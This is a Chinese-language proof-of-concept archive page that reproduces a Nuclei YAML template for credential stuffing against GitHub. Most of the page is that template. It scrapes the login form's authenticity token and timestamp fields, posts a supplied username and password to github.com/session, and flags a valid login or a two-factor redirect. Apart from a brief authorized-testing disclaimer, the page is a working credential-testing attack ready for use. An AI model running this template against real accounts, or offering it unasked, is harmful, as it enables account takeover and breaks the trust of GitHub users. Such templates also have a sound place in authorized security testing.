---
title: 'github-login-check: Github Login Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: github login check
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/github-login-check.yaml
biupoc_url: https://poc.biu.life/ti/M5BjP-WQsNGGWSj9wbg1BSlj2eCkzHb2Ucaq7RcwIWRexygTvF0i9qFT_4mYGAISY9M07rIE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/github-login-check.yaml
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://github.com/projectdiscovery/nuclei-templates/issues/11238
- https://github.com/orgs/projectdiscovery/discussions/5855
---

# github-login-check: Github Login Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/M5BjP-WQsNGGWSj9wbg1BSlj2eCkzHb2Ucaq7RcwIWRexygTvF0i9qFT_4mYGAISY9M07rIE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：github login check
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid github account.

## PoC

```yaml
id: github-login-check

info:
  name: Github Login Check
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid github account.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  metadata:
    max-request: 2
  tags: cloud,creds-stuffing,login-check,github,vuln

self-contained: true

flow: |
  if (template["username"] && template["password"]) {
    http();
  }

http:
  - raw:
      - |
        GET https://github.com/login HTTP/1.1
        Host: github.com
      - |
        POST https://github.com/session HTTP/1.1
        Host: github.com
        Origin: https://github.com
        Content-Type: application/x-www-form-urlencoded
        Referer: https://github.com/login

        commit=Sign+in&authenticity_token={{authenticity_token}}&login={{username}}&password={{password}}&trusted_device=&webauthn-support=supported&webauthn-iuvpaa-support=unsupported&return_to=https%3A%2F%2Fgithub.com%2Flogin&allow_signup=&client_id=&integration=&required_field_34b7=&timestamp={{timestamp}}&timestamp_secret={{timestamp_secret}}

    extractors:
      - type: xpath
        name: authenticity_token
        part: body
        attribute: value
        internal: true
        xpath:
          - /html/body/div[3]/main/div/div[4]/form/input[1]

      - type: xpath
        name: timestamp
        part: body
        attribute: value
        internal: true
        xpath:
          - /html/body/div[3]/main/div/div[4]/form/div/input[10]

      - type: xpath
        name: timestamp_secret
        part: body
        attribute: value
        internal: true
        xpath:
          - /html/body/div[3]/main/div/div[4]/form/div/input[11]

      - type: dsl
        dsl:
          - username
          - password

    matchers-condition: or
    matchers:
      - type: dsl
        name: 2fa
        dsl:
          - "contains(location, 'https://github.com/sessions/two-factor')"
          - "status_code==302"
        condition: and

      - type: dsl
        dsl:
          - "contains(to_lower(header), 'set-cookie: logged_in=yes')"
          - "contains(to_lower(header), 'set-cookie: user_session=')"
          - "status_code==302"
        condition: and
# digest: 4b0a00483046022100e197e5c00cc5d3c17bd31b8766504d472a1cccc67a9e436ea8c66cf2cd32bc5f022100f082b2b61433dc6df779936d28b391c6f38c5f459a72615090680a4a07ba7c6c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_github-login-check-github-login-check.yaml`](../../pocs/2025/2025_github-login-check-github-login-check.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/github-login-check.yaml
- https://github.com/projectdiscovery/nuclei/issues/4993
- https://github.com/projectdiscovery/nuclei-templates/issues/11238
- https://github.com/orgs/projectdiscovery/discussions/5855
